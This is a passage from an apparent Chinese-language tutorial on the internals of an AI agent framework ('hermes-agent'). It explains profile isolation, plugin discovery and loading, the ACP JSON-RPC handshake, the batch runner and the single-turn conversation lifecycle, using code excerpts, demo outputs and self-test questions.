        self._named_home = Path(owner_home).expanduser().absolute() if owner_home is not None else self.home_path
        # Whether the directory has existed while this manager served it (``_leads_here``): one removed before the
        # first lookup (background discovery) is removed, not never created.
        self._saw_home = os.path.isdir(self.home_path)
        self.legacy_notices = _plugin_process.legacy_notices
        self._discovery_lock = threading.RLock()
        self._discovered: bool = False
        # Set once a sweep has finished: ``_discovered`` flips when one starts (re-entrancy guard).
        self._sweep_finished: bool = False
        # A delivery waited the full budget for this manager's sweep once: its later deliveries stop waiting.
        self._sweep_wait_abandoned: bool = False
        # The plugin tree the last sweep ran against (``plugin_tree_signature`` under ``owner_home``); None
        # before the first.
        self.tree_signature: Optional[tuple] = None
        # True once a discovery re-applied plugin secret sources for this home: the per-home snapshot and
        # the installed scope may then hold plugin-supplied names, and a later discovery that finds NO
        # enabled plugin source (plugin removed / disabled) must still reconcile once to drop them.
        self._plugin_secret_sources_reconciled: bool = False
        self._cli_ref = None  # Set by CLI after plugin discovery
        self._gateway_message_injector: tuple[object, Callable] | None = None
```

类 docstring 点明职责：“Central manager that discovers, loads, and invokes plugins”。`scope_key` 归一化到 home 路径（Windows 上做大小写归一），`home_path` 与 `_named_home` 区分“按路径定位的作用域”和“按 profile 名命名的目录”；`_discovery_lock` 是 `RLock`，`_discovered / _sweep_finished` 是发现重入守卫。这些细节对应镜像里被简化掉的部分：真实工程支持后台并发扫描、插件卸载回滚、密钥源对账，镜像只保留发现、加载与冲突判定。

真实插件来源。 `hermes_cli/plugins.py` 头部 docstring 写明四类来源（L3-L8）：bundled `<repo>/plugins/<name>/`、user `~/.hermes/plugins/<name>/`、project `./.hermes/plugins/<name>/`（经 `HERMES_ENABLE_PROJECT_PLUGINS` 显式开启）、pip 包在 `hermes_agent.plugins` entry-point 组；同名冲突时 later sources win（project > user > bundled）。镜像把 bundled 去掉，收敛为 user / project / entry_point 三类（`plugins.py` L89-L105）：user 扫 `home/plugins/*/plugin.py`，project 扫 `<project_dir>/.hermes/plugins/*/plugin.py`，entry_point 按模块路径直接 import；同名时 project 覆盖前者。

配置与 home 路径派生。 镜像 `HermesConfig` 是一次运行的全部可调参数（预算、压缩阈值、记忆上限、模型与回退、技能/Curator、无人值守、子代理预算），真实工程这些默认值来自 `hermes_cli/config_defaults.py`（如 L59-L62 的 `agent.max_turns: None` 表示未配置即不限；L569 的压缩 `threshold: 0.50`）。镜像用 dataclass 默认值承载同样口径，`with_()` 调 `dataclasses.replace` 派生改后副本，原配置不动（`config.py` L42-L43）。

`HermesHome` 把所有落盘路径集中派生：

```
# ── mini_hermes/config.py（第 46–79 行，文件共 131 行）
class HermesHome:
    """单个 profile 的 HERMES_HOME。所有落盘路径都由它派生，绝不越过 profile 边界。"""

    def __init__(self, root: Path | str, profile: str = "main"):
        self.root = Path(root)
        self.profile = profile

    # ── 目录 ────────────────────────────────────────────────────────────
    @property
    def memories_dir(self) -> Path:
        return self.root / "memories"

    @property
    def memory_path(self) -> Path:
        return self.memories_dir / "MEMORY.md"

    @property
    def user_path(self) -> Path:
        return self.memories_dir / "USER.md"

    @property
    def sessions_db(self) -> Path:
        return self.root / "sessions.db"

    @property
    def skills_dir(self) -> Path:
        return self.root / "skills"

    @property
    def backups_dir(self) -> Path:
        return self.skills_dir / ".curator_backups"

    @property
    def archive_dir(self) -> Path:
```

逐项看：`memories_dir` 下挂 `MEMORY.md`/`USER.md`；`sessions_db` 是会话库；`skills_dir` 下挂 Curator 备份目录与归档目录；`plugins_dir`、`cron_dir/jobs.json`、`SOUL.md`、`gateway.pid` 全部在根目录内派生。`ProfileManager.home(profile)` 对 `main/default/空` 返回根目录本身，其余 profile 返回 `root/profiles/<name>`（`config.py` L121-L124）。这就是“两个 profile 文件系统层面互不可见”的实现：记忆文件、会话库、技能、cron、PID、人格文件各走各的目录，进程间不共享 home 下的任何状态。真实工程的路径解析在 `hermes_constants.py`（`hermes_root_for_environment`、`profile_layout_home` 等），并支持符号 profile 与打包安装布局，镜像用 `root/profiles/<name>` 单一布局表达同一条边界。

插件加载与隔离。 镜像 `discover` 只收集清单（来源、名字、路径），`load` 才真正按来源导入模块、取 `register(ctx)` 并执行注册；任何一步失败都记到 `PluginRecord.error`，`loaded=False`，不抛出中断主流程：

```
# ── mini_hermes/plugins.py（第 89–132 行，文件共 142 行）
    def discover(self, *, project_dir: Path | str | None = None, entry_points: list[tuple[str, str]] | None = None) -> list[dict[str, str]]:
        found: list[dict[str, str]] = []
        for p in sorted(Path(self.home.plugins_dir).glob("*/plugin.py")) if Path(self.home.plugins_dir).is_dir() else []:
            found.append({"name": p.parent.name, "source": "user", "path": str(p)})
        if project_dir:
            pdir = Path(project_dir) / ".hermes" / "plugins"
            if pdir.is_dir():
                for d in sorted(x for x in pdir.iterdir() if x.is_dir() and (x / "plugin.py").is_file()):
                    found.append({"name": d.name, "source": "project", "path": str(d / "plugin.py")})
        for name, module in entry_points or []:  # pip entry point 的替身：("name", "module.path")
            found.append({"name": name, "source": "entry_point", "path": module})
        seen: dict[str, dict[str, str]] = {}
        for item in found:  # 后发现的同名插件覆盖前者（project > user > entry_point 由调用顺序决定）
            seen.setdefault(item["name"], item)
            if item["source"] == "project":
                seen[item["name"]] = item
        return [seen[k] for k in sorted(seen)]

    def load(self, discovered: list[dict[str, str]], *, enabled: set[str] | None = None) -> list[PluginRecord]:
        for item in discovered:
            name = item["name"]
            if enabled is not None and name not in enabled:
                continue
            rec = self.records.get(name) or PluginRecord(name=name, source=item["source"], path=item["path"])
            self.records[name] = rec
            try:
                if item["source"] == "entry_point":
                    module = __import__(item["path"], fromlist=["register"])
                else:
                    spec = importlib.util.spec_from_file_location(f"hermes_plugin_{name}", item["path"])
                    if spec is None or spec.loader is None:
                        raise ImportError(f"无法加载 {item['path']}")
                    module: ModuleType = importlib.util.module_from_spec(spec)
                    sys.modules[spec.name] = module
                    spec.loader.exec_module(module)
                register = getattr(module, "register", None)
                if register is None:
                    raise AttributeError("插件缺少 register(ctx)")
                register(PluginContext(name, self))
                rec.loaded = True
            except Exception as exc:  # 插件加载失败不能拖垮主程序
                rec.loaded = False
                rec.error = f"{type(exc).__name__}: {exc}"
        return list(self.records.values())
```

`PluginContext` 的注册面是收窄过的：`register_tool` 进工具注册表并打上 `plugin:<name>` 工具集；`register_hook` 挂到 `pre_tool_call / post_tool_call` 或额外钩子表；`register_command` 登记命令与处理器；`select_memory_provider`、`select_context_engine` 是单选登记——已有选择者时再选直接抛 `PluginConflictError`（`plugins.py` L62-L73）。设计意图是插件只能通过注册面扩展内核，不能拿到 agent 的历史、模型或内部状态；单选约束保证记忆提供者与上下文引擎不会出现“两个提供者同时生效、召回互相覆盖”的歧义。

真实路径解析比镜像多几层：`hermes_constants.py` 负责把 `HERMES_HOME`、环境变量、符号 profile 与打包安装布局折算成根目录与 profile 名，`profile_layout_root` / `profile_layout_home` 识别 `<root>/profiles/<name>` 布局；镜像只保留 `root` 与 `root/profiles/<name>` 两种。配置默认值集中在 `hermes_cli/config_defaults.py`：预算、压缩阈值、记忆上限、技能与 Curator 策略、无人值守开关、子代理预算各成区段，`agent.max_turns` 未配置即不限（L59-L62），压缩 `threshold: 0.50`（L569）；镜像 `HermesConfig` 用 dataclass 默认值一一对应这些口径。`PluginContext` 之所以只暴露注册面，是为了让插件拿不到历史消息、模型句柄与内部状态：工具注册带 `plugin:<name>` 工具集标记，hook 归属记到插件名，命令登记处理器；记忆提供者与上下文引擎的单选登记是注册面上唯一的“全局二选一”入口。真实工程的插件清单还包含 `plugin.yaml` 元数据、启用/禁用名单与密钥来源，镜像只保留 `register(ctx)` 约定与冲突记录。

插件记录的生命周期也值得一看：`PluginRecord` 记录名字、来源、路径、已加载标志、工具/hook/命令清单与错误信息；发现阶段只写清单，加载阶段逐条 try/except，失败后 `loaded=False` 并把异常类型与消息写进 `error`，`summary()` 把这些记录原样列出，便于排障时判断某个工具/命令来自哪个插件、为何没注册成功（`plugins.py` L24-L33、L107-L132、L140-L142）。这种“清单与加载分离”的设计与真实工程的 `LoadedPlugin` / 台账一致：先收集元数据与启用状态，再决定导入顺序与失败隔离，避免一个坏插件在收集阶段就中断整轮扫描。配置侧的不可变替换还贯穿到子代理与插件：子代理继承父配置时派生一份独立副本，插件读到的配置快照不会在运行中被别处改写。

为什么这样设计 / 代价是什么： profile 隔离把爆炸半径限制在单个 home 目录：一个实验 profile 写坏记忆、污染会话库、装错插件，都不影响主 profile；无人值守场景下这是一道硬性安全边界（第 25 章）。插件收窄到注册面，好处是加载失败可隔离、冲突可显式报错、插件无法越权读内部状态。代价有三：一是 home 目录即信任边界，plugin 目录里的代码等价于本地代码，隔离只到“文件不串”，不到“沙箱拦截”；二是单选约束意味着想并存两个记忆提供者需要内核侧改造，插件层无法自行组合；三是不可变配置虽然避免了运行中被悄悄改写，但每次派生都要 `replace` 整个对象，深层嵌套配置的更新成本高于可变 dict。

### 四、动手验证

执行：

```
python demos\run_all.py --check demo_04
```

或直接：

```
python demos\demo_04_profiles_plugins.py
```

快照 `outputs/expected/demo_04_profiles_plugins.txt` 的关键输出：

```
- 派生后 max_turns: 20
- 原配置 max_turns 未变: 500
- cost 记忆路径: <WORK>\profiles_root\profiles\cost\memories\MEMORY.md
- cost 目录下看不到 main 记忆: True
- 注册表可用工具: ["ep_tool", "hello_tool"]
- welcome 失败原因类型: PluginConflictError
- broken 失败原因类型: RuntimeError
- hello / ep 仍正常加载: {"ep": true, "hello": true}
```

可核对四点：`with_()` 派生不改变原配置；两个 profile 的记忆路径分属不同目录、互不可见；第二个选择记忆提供者的插件记为 `PluginConflictError` 加载失败；模块级抛错的坏插件被隔离，其余插件照常注册。

### 五、自测题与答案

1. `hermes -p cost` 之后，哪些东西落在 `profiles/cost/` 下？为什么两个 profile 的会话互不可见？

答案：记忆 `MEMORY.md/USER.md`、`sessions.db`、技能目录、插件目录、cron jobs、`SOUL.md`、`gateway.pid` 都由 `HermesHome` 从该 profile 根目录派生（`config.py` L54-L100）。会话库路径不同、进程不共享 home 状态，因此互不可见；跨 profile 共享只能通过显式复制或外部记忆提供者。

2. `with_(max_turns=20)` 为什么不会改掉原来的配置？这种写法防的是什么问题？

答案：`with_()` 调 `dataclasses.replace` 返回新实例，原实例保留（`config.py` L42-L43）。它防的是运行中配置被隐式改写导致的“同一轮里前后参数不一致”，也便于把配置作为值对象在入口、子代理与插件之间传递。

3. 插件的三种发现来源分别在哪里找插件？同名冲突时谁覆盖谁？

答案：镜像口径：user 扫 `home/plugins/<name>/plugin.py`，project 扫 `<project>/.hermes/plugins/<name>/plugin.py`，entry_point 按模块路径 import（`plugins.py` L89-L105）；同名时 project 覆盖 user，entry_point 不覆盖目录插件。真实工程另有 bundled 目录，优先级 project > user > bundled。

4. 为什么记忆提供者和上下文引擎要做成单选？两个插件都注册会发生什么？

答案：单选避免“两个提供者同时召回、上下文来源互相覆盖”的歧义；`select_memory_provider`/`select_context_engine` 在已有选择者时再选抛 `PluginConflictError`，该插件记为加载失败（`plugins.py` L62-L73）。需要并存多提供者属于内核侧扩展，不能在插件层自行叠加。

5. 面试追问：Profile 隔离算不算沙箱？插件坏了会不会影响主程序？

答案：profile 是文件系统与数据边界，不是执行沙箱——插件代码等价于本地代码，仍能读写 home 与进程环境；隔离保证的是状态不串、失败可隔离。坏插件在镜像 `load` 里被 try/except 记为 `loaded=False`，不中断其余插件与主程序（`plugins.py` L114-L131）；真实工程另加后台扫描、密钥对账与卸载回滚，但同样不提供操作系统级隔离（执行隔离由终端后端承担，第 19、25 章）。

## 第 5 章 ACP 与批处理入口

这一章对照案例 `demos/demo_05_acp_batch.py`（快照 `outputs/expected/demo_05_acp_batch.txt`），补齐最后两类入口：ACP（Agent Client Protocol）通过 stdio 上的 JSON-RPC 把 agent 暴露给 VS Code / Zed / JetBrains 等编辑器；Batch Runner 用同一工厂逐条起全新会话批量产出轨迹；最后回到 Python 库直接调用与回调注入。真实锚点在 `acp_adapter/gateway_server.py`、`acp_adapter/entry.py`、`batch_runner.py`；教学镜像为 `mini_hermes/entries.py`。

### 一、本章目标与前置

1. 讲清 ACP 三段握手：`initialize` 协商协议版本与能力、`session/new` 开独立会话、`session/prompt` 跑一轮；未知 method 回 JSON-RPC `-32601` 错误并保留原请求 id。

2. 看清 `serve()` 线路层：按行读 JSON-RPC 请求、按行回写响应，解析失败回 `-32700`；会话在服务端按 `sessionId` 缓存。

3. 区分 Batch Runner 与库入口：批量任务每条一个全新会话、互不共享历史；各入口最终共用同一套 provider 解析与工具注册表。

前置：第 1 章已对比 `run_conversation` 与 `chat`；第 2 章已知 Gateway 按会话键缓存 agent。本章先读 `mini_hermes/entries.py` 的 `ACPServer` 与 `run_batch`。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| ACP（Agent Client Protocol） | 编辑器与 agent 进程之间的 JSON-RPC 协议，stdio 为传输层 | `ACPServer` |
| JSON-RPC 2.0 | 请求/响应帧格式：`jsonrpc`、`id`、`method`、`params`；错误含 `code` 与 `message` | `handle` |
| `session/new` | 创建独立会话并返回 `sessionId`，后续 prompt 挂在该会话上 | gateway_server `new_session` |
| `session/prompt` | 向指定会话投递一段文本内容并跑一轮，返回 stopReason 与文本 | gateway_server `prompt` |
| `-32601` | JSON-RPC 标准错误码：method not found；`-32700` 为解析错误 | `ACPServer.handle` |
| Batch Runner | 批量遍历数据集、每条新会话跑一轮并归集统计与轨迹的入口 | `batch_runner.py` |
| 回调注入 | 入口构造 agent 时传入进度/思考/流式等回调，内核在对应时机触发 | `run_agent.py` 构造形参 |

### 三、真实源码逐段讲解

ACP 握手第一棒：`initialize`。 真实编辑器连上 agent 进程后先发 `initialize`，服务端回协议版本、agent 实现信息与能力声明（是否支持图片、能否 load/fork/list/resume 会话等）：

```
# ── hermes-agent/acp_adapter/gateway_server.py（第 171–180 行，文件共 1546 行）
    async def initialize(self, **kwargs):
        from hermes_cli import __version__
        from acp_adapter.auth import build_auth_methods
        return InitializeResponse(protocol_version=acp.PROTOCOL_VERSION,
            agent_info=Implementation(name="hermes-agent", version=__version__),
            agent_capabilities=AgentCapabilities(load_session=True,
                prompt_capabilities=PromptCapabilities(image=True),
                session_capabilities=SessionCapabilities(close=SessionCloseCapabilities(), fork=SessionForkCapabilities(),
                                                         list=SessionListCapabilities(), resume=SessionResumeCapabilities())),
            auth_methods=build_auth_methods())
```

`InitializeResponse` 带 `protocol_version`、`agent_info`（name/version）、`agent_capabilities`（会话能力与 prompt 能力）与认证方式。镜像对应 `ACPServer.handle` 里 `initialize` 分支：回 `protocolVersion: 1`、`agentInfo`（name/version）、`agentCapabilities.promptCapabilities.image=False`（`entries.py` L108-L112）。能力声明先于会话创建，编辑器据此决定要不要上传附件、能不能恢复历史会话。

第二棒：`session/new`。 真实实现里，`new_session` 先向内部网关侧查运行时描述与策略，再申请创建会话、采纳快照、登记编辑器 MCP 服务器，最后返回 `sessionId` 与会话字段：

```
# ── hermes-agent/acp_adapter/gateway_server.py（第 334–357 行，文件共 1546 行）
    async def new_session(self, cwd, mcp_servers=None, **kwargs):
        client = await self._client()
        descriptor = await client.rpc("runtime.describe")
        if ("acp" not in descriptor.get("session_create", {}).get("sources", [])
                or "acp-editor-policy-v1" not in descriptor.get("capabilities", [])):
            raise GatewayClientError("acp_policy_unavailable")
        from hermes_cli.gateway_chat import env_launch_flags
        # `hermes acp --yolo` / `--safe-mode` / ... reach this process as their env equivalents; the
        # owner does not inherit them, so they freeze into this session's policy or not at all.
        flags = env_launch_flags()
        if flags.get("safe_mode") or flags.get("ignore_user_config"):
            flags.update(_bypass_route())
        snapshot = await client.rpc("session.create", request_id=uuid.uuid4().hex,
            source="acp", cwd=_translate_acp_cwd(cwd),
            editor={"mcp_servers": [s.model_dump(by_alias=True) for s in mcp_servers or []],
                    "edit_approval_policy": "ask"}, **flags)
        session_id = snapshot["session_id"]
        await self._adopt(session_id, snapshot, allow_open=True)
        if mcp_servers:
            self._editor_mcp[session_id] = {
                "mcp_servers": [s.model_dump(by_alias=True) for s in mcp_servers]}
        info = snapshot.get("info") or await client.rpc("session.info", session_id=session_id)
        await self._request_live_reasoning(client, session_id)
        return NewSessionResponse(session_id=session_id, **await self._session_fields(session_id, info, session_id))
```

要点：会话创建在内部网关侧完成，ACP 适配器只做参数翻译与快照采纳；编辑器传入的 `cwd` 经 `_translate_acp_cwd` 转换，`mcp_servers` 挂到该会话上。镜像简化为：`session/new` 调 `make_agent(cwd=...)` 起一个 agent，生成 `acp_<hex8>` 会话号存进 `self.sessions`，返回 `sessionId`（`entries.py` L113-L117）。

第三棒：`session/prompt`。 真实 `prompt` 先校验会话快照存在、处理未知恢复态与斜杠命令，再把内容装配后提交回合；返回 `PromptResponse(stop_reason=...)`。镜像 `session/prompt` 从 `params.prompt` 的 content blocks 拼出文本（只取 `type=text`），跑 `run_conversation` 后回 `stopReason`、文本与 usage（迭代次数、消息数）（`entries.py` L118-L126）。未知 method 走兜底错误：`-32601 method not found: <method>`，错误帧带原请求 id（`entries.py` L129）。

线路层 `serve()`。 真实 ACP 以 stdio 为传输：一行一帧 JSON-RPC。镜像 `serve()` 按行读入，`json.loads` 失败回 `-32700` 解析错误，否则把 `handle()` 的结果序列化后按行写出并 flush：

```
# ── mini_hermes/entries.py（第 131–146 行，文件共 169 行）
    def serve(self, instream: io.TextIOBase, outstream: io.TextIOBase) -> int:
        """按行读 JSON-RPC 请求、写 JSON-RPC 响应；返回处理条数。"""
        count = 0
        for line in instream:
            line = line.strip()
            if not line:
                continue
            try:
                req = json.loads(line)
            except json.JSONDecodeError:
                outstream.write(json.dumps({"jsonrpc": "2.0", "id": None, "error": {"code": -32700, "message": "parse error"}}) + "\n")
                continue
            outstream.write(json.dumps(self.handle(req), ensure_ascii=False) + "\n")
            outstream.flush()
            count += 1
        return count
```

这段与真实 `acp_adapter/entry.py` 的 `serve()` 协程同构：真实入口在 `main()` 里装配网关与适配器后进入事件循环，逐帧收发；镜像用 `io.StringIO` 模拟输入输出缓冲，验证“三请求对应三响应、响应 id 序列与请求一致”。`session/cancel` 是镜像支持的一个额外方法（`entries.py` L127-L128），真实工程的取消走 `cancel` 方法与忙碌回合的中断协议。

Batch Runner。 真实批处理入口管理数据集、批次、检查点与统计，每个任务在独立上下文里跑一轮，工具统计、推理统计与错误计数归集后落 JSONL 轨迹：

```
# ── hermes-agent/batch_runner.py（第 431–457 行，文件共 1028 行）
class BatchRunner:
    """Manages batch processing of agent prompts with checkpointing and statistics."""

    def __init__(
        self,
        dataset_file: str,
        batch_size: int,
        run_name: str,
        distribution: str = "default",
        max_iterations: int = 10,
        base_url: str | None = None,
        api_key: str | None = None,
        model: str = "claude-opus-4-20250514",
        num_workers: int = 4,
        verbose: bool = False,
        ephemeral_system_prompt: str | None = None,
        log_prefix_chars: int = 100,
        providers_allowed: list[str] | None = None,
        providers_ignored: list[str] | None = None,
        providers_order: list[str] | None = None,
        provider_sort: str | None = None,
        openrouter_min_coding_score: Optional[float] = None,

        reasoning_config: dict[str, Any] | None = None,
        prefill_messages: list[dict[str, Any]] | None = None,
        max_samples: int | None = None,
    ):
```

`BatchRunner.__init__` 收数据集文件、批次大小、运行名、分发策略、迭代上限、模型与 provider 白名单等；`ephemeral_system_prompt` 只在执行期使用、不写进轨迹（docstring L458-L460）。镜像 `run_batch` 是它的最小等价：同一 `make_agent` 工厂逐条任务新起 agent、跑 `run_conversation`，每条一个 `EntryResult`，`task_index` 记入 `extra`（`entries.py` L78-L85）。三条任务会话互不相同、历史互不共享——这与 cron 触发“新无历史 agent”是同一条隔离原则（第 24 章）。

库入口与回调注入。 回到最底层：Python 程序直接 `new AIAgent(...)` 后调 `run_conversation()` 就是库入口（第 1 章 `run_library`）。真实工程在构造期接受 20+ 回调形参（工具进度、思考、推理、澄清、流式增量、步进、状态等，`run_agent.py` L253-L266 一带），入口侧按形态选择挂哪些：CLI 挂流式渲染与进度 spinner，Gateway 挂平台消息推送，ACP 挂事件通知，Batch 只归集统计。所有入口共享同一套 provider 解析（第 8 章）与工具注册表（第 18 章），回调只是观察面，不改变循环本身。

真实入口在 `acp_adapter/entry.py`：`main()` 解析参数、装配网关与适配器后进入异步 `serve()` 循环，逐帧读取 JSON-RPC、派发方法、回写响应；`gateway_server.py` 上的方法名与协议方法一一对应（`initialize`、`new_session`、`prompt`、`cancel`、`load_session`、`list_sessions` 等），未知方法由协议层统一回 method-not-found。镜像把这条循环压成 `ACPServer.handle` 的分支表加 `serve()` 的按行收发。所有入口共享的是同一套底层：provider 解析按“显式参数 → provider 检测 → base URL 启发式 → 默认”的优先级走（第 8 章），工具注册表在导入时注册、按工具集开关可用性（第 18 章），回调只是观察面。回调按职责归并为工具进度、思考、推理、澄清、流式增量、步进、状态等类别，CLI 挂终端渲染、Gateway 挂平台推送、ACP 挂事件通知、Batch 只归集统计；新增入口不需要重新实现循环，只要选择挂载哪些回调、把结果包成对应形态。

ACP 服务端的会话缓存与取消语义也对应真实协议：`self.sessions` 按 sessionId 存 agent 实例，`session/prompt` 先查缓存、查不到回 `-32602 unknown sessionId`；`session/cancel` 回取消确认，真实工程的取消还要联动在跑回合的中断标志与忙碌回合回收。Batch Runner 侧，真实工程把工具统计、推理统计、错误计数按任务合并并落 JSONL 轨迹，`_failure_result` 为失败任务留下结构化结果；镜像只把每条任务的答复、会话与迭代次数收进 EntryResult，轨迹导出在第 17 章单独展开。值得注意的是，批处理与 ACP 都不自带 provider 与工具集：模型接入走全局 provider 解析，工具清单走全局注册表，入口只决定会话生命周期与结果形态，这与第 1 章“入口收窄、内核统一”的结论闭合。

对照真实源码还应注意：ACP 适配器不直接持有模型句柄，会话创建、模型选择与工具注入都交回内部网关侧完成，适配器只做协议帧与内部快照之间的翻译；这与 Gateway 适配器只做平台翻译是同一条分层原则。编辑器断开后会话由网关侧保留，下次 `load_session` / `resume_session` 可重新挂载，这也是 ACP 区别于一次性 CLI 的常驻特征。

为什么这样设计 / 代价是什么： ACP 把 agent 包成 JSON-RPC 服务，编辑器不需要理解内部循环，只需按协议发握手、建会话、投 prompt；代价是多了一层协议翻译与进程编排，能力边界受协议约束（附件、审批、澄清都要协议层有对应帧），且 stdio 线路要求严格的一帧一行、错误码遵循 JSON-RPC 标准。Batch Runner 把批量轨迹生产从交互入口剥离，好处是数据集可重放、统计可归集；代价是每条任务都要独立构造 agent 与上下文，重复的 provider 解析与技能扫描成为固定开销，且批量无人值守时同样受审批与安全边界约束（第 25 章）。

### 四、动手验证

执行：

```
python demos\run_all.py --check demo_05
```

或直接：

```
python demos\demo_05_acp_batch.py
```

快照 `outputs/expected/demo_05_acp_batch.txt` 的关键输出：

```
- initialize agentInfo: {"name": "mini_hermes", "version": "0.1"}
- session/prompt 答复: 已记录：任务完成。
- usage: {"iterations": 1, "messages": 2}
- 响应 id 序列: [1, 2, 3]
- 错误 code: -32601
- 错误 id 保留: True
- 三条任务 session 互不相同: True
```

可核对四点：三段握手按序返回、响应 id 与请求对齐；未知方法回 `-32601` 且保留原 id；`serve()` 线路层三请求对应三响应；批处理三条任务会话号互不相同、答复一致。

### 五、自测题与答案

1. ACP 一个完整回合要走哪三段方法？各自返回什么关键信息？

答案：`initialize` 回协议版本、agentInfo 与能力声明；`session/new` 回 `sessionId`；`session/prompt` 回 stopReason、答复文本与 usage（镜像 `entries.py` L108-L126；真实 `gateway_server.py` L171-L180、L334-L357、L937 起）。

2. 未知 ACP 方法返回什么错误码？解析不了的帧呢？请求 id 怎么处理？

答案：未知方法回 `-32601 method not found`；JSON 解析失败回 `-32700 parse error`；错误帧携带原请求 id（镜像 `entries.py` L121、L129、L141）。这是 JSON-RPC 2.0 标准约定，编辑器据此把错误对回对应请求。

3. Batch Runner 为什么每条任务新起一个 agent？它与 cron 触发有什么共同原则？

答案：批量轨迹要求任务间互不污染历史，因此每条任务由同一工厂新起 agent、新会话（`entries.py` L78-L85）；cron 每次触发同样新建无历史 agent（第 24 章）。共同原则是：自动化入口不继承交互会话的上下文，隔离由入口侧保证。

4. 各入口共享哪些内核能力？回调注入改变循环本身吗？

答案：共享 provider 解析、工具注册表、单轮循环、压缩与持久化；回调（进度、思考、推理、流式、状态等）只是观察面，在内核对应时机触发，不改变循环流程。镜像依据：`entries.py` 各入口最终都调 `run_conversation`；真实依据 `run_agent.py` 构造期回调形参。

5. 面试追问：用 ACP 把 agent 接到编辑器，相比直接在终端里跑 CLI，工程上多付出了什么、又得到了什么？

答案：得到的是编辑器内的会话管理、附件上传、审批/澄清卡片与事件通知，agent 可作为后台进程长期存在；付出的是协议翻译层、stdio 帧编排与能力边界对齐成本，附件、危险命令审批等都要有协议帧承接。代价与收益在第 26、30 章对照多平台表达与其他 Harness 时再展开。

# 第二篇 核心循环与模型接入

本篇进入 Hermes 的运行心脏：一条用户消息从进入 `AIAgent`，到被组装成请求、发到模型、回填工具结果、再落库返回，中间经历了哪些确定步骤；循环在什么条件下可以被中断、工具如何并发执行又按序回填、迭代预算如何兜底；模型侧如何在三种 API 模式之间收敛、provider 回退链如何切换与刷新凭据；Prompt 如何分三层冻结组装，上下文又在什么阈值下被成对压缩、缓存断点落在哪里。第 6–11 章对应案例 `demo_06` 至 `demo_11`，教学内核分别落在 `mini_hermes/loop.py`、`provider.py`、`prompt.py`、`persona.py`、`compaction.py`。

## 第 6 章 AIAgent 单轮生命周期

本章讲清一次对话（one turn，一轮）在门面方法里走完的完整九步：追加用户消息、复用冻结 prompt、预检压缩、按模式构建 API 消息、注入临时通知层、打缓存断点、可中断 API 调用、有工具调用则回环、纯文本则持久化返回。对应案例 `demos/demo_06_turn_lifecycle.py`，快照 `outputs/expected/demo_06_turn_lifecycle.txt`，教学内核在 `mini_hermes/loop.py`。读完你应当能按事件序列复述一轮对话，并指出每一步对应的真实源码文件。

### 一、本章目标与前置

1. 目标 1：掌握 `run_conversation` 单轮生命周期的九步顺序，理解每一步写入/读取了哪份状态（`self.messages`、`self.frozen`、`self.events`、会话库）。

2. 目标 2：区分 `chat` 与 `run_conversation` 两个门面方法的差异，知道真实工程里门面、循环、回合片段（turn slice）各住在哪一层。

3. 目标 3：把 mini 内核的事件骨架（`prompt_frozen / prompt_ready / step / request / api_call / tool_calls / tool_result / final`）和真实 `conversation_loop.py` 的回合编排对应起来。

前置：第 0.2 节已讲过同步循环与冻结快照、第 0.3 节讲过统一消息格式；需要先读 `mini_hermes/loop.py` 的 `AIAgent.run_conversation` 与 `mini_hermes/message.py` 的消息构造器。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 单轮（one turn） | 从一次用户输入到给出最终答复的完整回合，可含多轮工具调用回环 | `run_conversation` 整体 |
| 门面（facade） | 对外暴露的薄方法，把调用转发给内部循环实现，屏蔽 mixin 与模块拆分 | `turn_facade.py` 的 `run_conversation` / `chat` |
| 冻结 prompt（frozen prompt） | 会话开始时构建一次、本轮复用的 system prompt，中途不改写 | `_ensure_frozen` / `FrozenPrompt` |
| 预检压缩（preflight） | 每轮开头按 50% 阈值判断是否先折叠早段历史再发请求 | 生命周期第 3 步 |
| 临时通知层（volatile notices） | 只拼进本次请求、不落库的预算警告与上下文压力提示 | 生命周期第 5 步 |
| 事件骨架（event skeleton） | 本轮依次发出的事件类型序列，用于断言步骤顺序与排障 | `res.events` 的 `type` 字段 |
| 回合片段（turn slice） | 真实工程把一轮拆到 `agent/turn_*.py` 一组职责文件里的执行单元 | `turn_tool_round.py`、`turn_finalizer.py` 等 |

### 三、真实源码逐段讲解

门面层：`chat` 只是 `run_conversation` 的薄包装。 真实工程里 `AIAgent` 由一组 mixin 拼出来（见 `run_agent.py:216` 的类声明），对外的两个对话入口定义在 `agent/turn_facade.py`。`run_conversation` 接收消息、历史、流式回调等一整套参数，转发给 `agent/conversation_loop.py` 的同名函数；`chat` 更薄，只取 `run_conversation` 结果里的 `final_response` 字符串。两者的差别不是两套循环，而是返回值粒度：`run_conversation` 返回带 `final_response`、会话边界、用量等字段的字典，`chat` 返回最终答复文本。

```
# ── hermes-agent/agent/turn_facade.py（第 45–59 行，文件共 267 行）
    def run_conversation(
        self, user_message: Any, system_message: str | None=None,
        conversation_history: list[dict[str, Any]] | None=None, task_id: str | None=None,
        stream_callback: Optional[callable]=None, persist_user_message: Optional[Any]=None,
        persist_user_timestamp: Optional[float]=None, persist_user_display_kind: Optional[str]=None,
        persist_user_display_metadata: Optional[dict[str, Any]]=None,
        persist_user_platform_id: Optional[str]=None,
        persist_user_message_uid: Optional[str]=None,
        turn_author: Optional[dict[str, Any]] = None,
        relay_metadata: Optional[dict[str, Any]] = None,
        title_user_message: Optional[str]=None,
        prelude: Optional[Generator]=None,
        *, hold_silence_reply: bool = False,
    ) -> dict[str, Any]:
        """Forwarder — see ``agent.conversation_loop.run_conversation``."""
```

> `chat` 方法本体在 `agent/turn_facade.py:263-265`，只取 `run_conversation` 结果的 `final_response` 字符串。

循环层：一轮的入口在 `conversation_loop.run_conversation`。 真实工程的 `run_conversation`（`agent/conversation_loop.py:1802`）前面挂了重试回执、观察器、语音路由、缓存预热收尾等一整套上下文管理器，真正的回合逻辑在 `_run_conversation_turn` 里；而 system prompt 的恢复或重建由 `_restore_or_build_system_prompt` 完成：先从会话库读已缓存的 prompt，校验它和当前运行时（模型、能力面）是否匹配，匹配则复用以保住上游前缀缓存（prefix cache），不匹配或库读失败才重建。这正是 mini 内核里“首次 `prompt_frozen`、后续 `prompt_ready / prompt_reused`”事件对应的真实机制。

```
# ── hermes-agent/agent/conversation_loop.py（第 805–830 行，文件共 1988 行）
def _restore_or_build_system_prompt(agent, system_message, conversation_history):
    """Restore the cached system prompt from the session DB or build it fresh.

    Mutates ``agent._cached_system_prompt`` and persists a freshly-built prompt on first
